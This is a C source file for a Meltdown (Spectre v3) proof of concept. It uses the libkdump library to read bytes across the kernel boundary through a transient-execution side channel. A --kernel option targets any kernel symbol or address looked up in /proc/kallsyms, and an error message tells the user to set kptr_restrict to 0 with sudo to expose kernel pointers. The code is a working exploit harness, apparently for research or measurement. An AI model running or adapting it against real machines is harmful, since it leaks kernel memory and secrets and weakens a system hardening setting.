#include "libkdump.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sched.h>
#include "poc.h"

const char *strings[] = {
    "If you can read this, at least the auto configuration is working. "
    "Generating witty test message... Go ahead with the real exploit if you "
    "dare. Have a good day. Welcome to the wonderful world of "
    "microarchitectural attacks. Pay no attention to the content of this "
    "string. Please wait while we steal your secrets... Would you like fries "
    "with that? (insert random quote here) Don't panic... Wait, do you smell "
    "something burning? How did you get here? This message is longer than "
    "upstream's 64 bytes on purpose: libkdump_read costs about 7.4 sampler "
    "samples per byte on this host and the process itself a fixed ~51, so "
    "roughly 264 bytes lands near 2000 samples. Keep it long enough for the "
    "--attempts value in use.",
    "Go ahead with the real exploit if you dare",
    "Have a good day.",
    "Welcome to the wonderful world of microarchitectural attacks",
    "Pay no attention to the content of this string",
    "Please wait while we steal your secrets...",
    "Would you like fries with that?",
    "(insert random quote here)",
    "Don't panic...",
    "Wait, do you smell something burning?",
    "How did you get here?"};

/* Resolve a kernel symbol's address from /proc/kallsyms. Requires root (or
 * kptr_restrict==0); without it every address reads back as 0. */
static unsigned long long kallsyms_lookup(const char *sym)
{
  FILE *f = fopen("/proc/kallsyms", "r");
  char line[512], name[256], type;
  unsigned long long addr;

  if (!f)
    return 0;
  while (fgets(line, sizeof(line), f)) {
    if (sscanf(line, "%llx %c %255s", &addr, &type, name) == 3 &&
        strcmp(name, sym) == 0) {
      fclose(f);
      return addr;
    }
  }
  fclose(f);
  return 0;
}

int main(int argc, char *argv[]) {
  struct poc_options options;
  libkdump_config_t config;
  const char *kernel_sym = NULL;
  unsigned long long kernel_addr = 0;
  const char *target_str;
  size_t base;
  unsigned n;
  struct poc_result result;
  char **filtered;
  int nf = 0;

  /* --kernel SYM|0xADDR : attack a KERNEL address. This is what makes the
   * load fault, which is the precondition for any speculation at all. Without
   * it the PoC reads its own .rodata and never enters a transient window.
   * poc_parse() does not know the flag, so strip it first. */
  filtered = calloc((size_t)argc + 1, sizeof(*filtered));
  if (!filtered)
    return 2;
  filtered[nf++] = argv[0];
  for (int i = 1; i < argc; i++) {
    if (!strcmp(argv[i], "--kernel") && i + 1 < argc)
      kernel_sym = argv[++i];
    else
      filtered[nf++] = argv[i];
  }
  filtered[nf] = NULL;
  options = poc_parse(nf, filtered, 264);
  free(filtered);

  if (kernel_sym) {
    if (!strncmp(kernel_sym, "0x", 2))
      kernel_addr = strtoull(kernel_sym, NULL, 0);
    else
      kernel_addr = kallsyms_lookup(kernel_sym);
    if (!kernel_addr) {
      fprintf(stderr, "meltdown: cannot resolve '%s' from /proc/kallsyms.\n"
              "  /proc/kallsyms needs root, or kptr_restrict=0:\n"
              "    sudo sh -c 'echo 0 > /proc/sys/kernel/kptr_restrict'\n"
              "  then re-run.\n", kernel_sym);
      return 2;
    }
    target_str = NULL;
    base = (size_t)kernel_addr;
  } else {
    target_str = strings[0];
    base = (size_t)target_str;
  }

  config = libkdump_get_autoconfig();
  libkdump_init(config);

  n = options.attempts;
  if (target_str && n > strlen(target_str))
    n = strlen(target_str);
  if (n > 256)
    n = 256;
  result = poc_results(n, n);

  for (unsigned index = 0; index < n; index++) {
    int value = libkdump_read(base + index);
    result.attempted++;
    if (value < 0 || value > 255) {
      result.unresolved++;
      result.values[index] = 0xff;
    } else {
      result.values[index] = (unsigned char)value;
      if (target_str && value == target_str[index])
        result.correct++;
    }
  }

  libkdump_cleanup();
  return poc_report("spectrev3", "byte", &result);
}
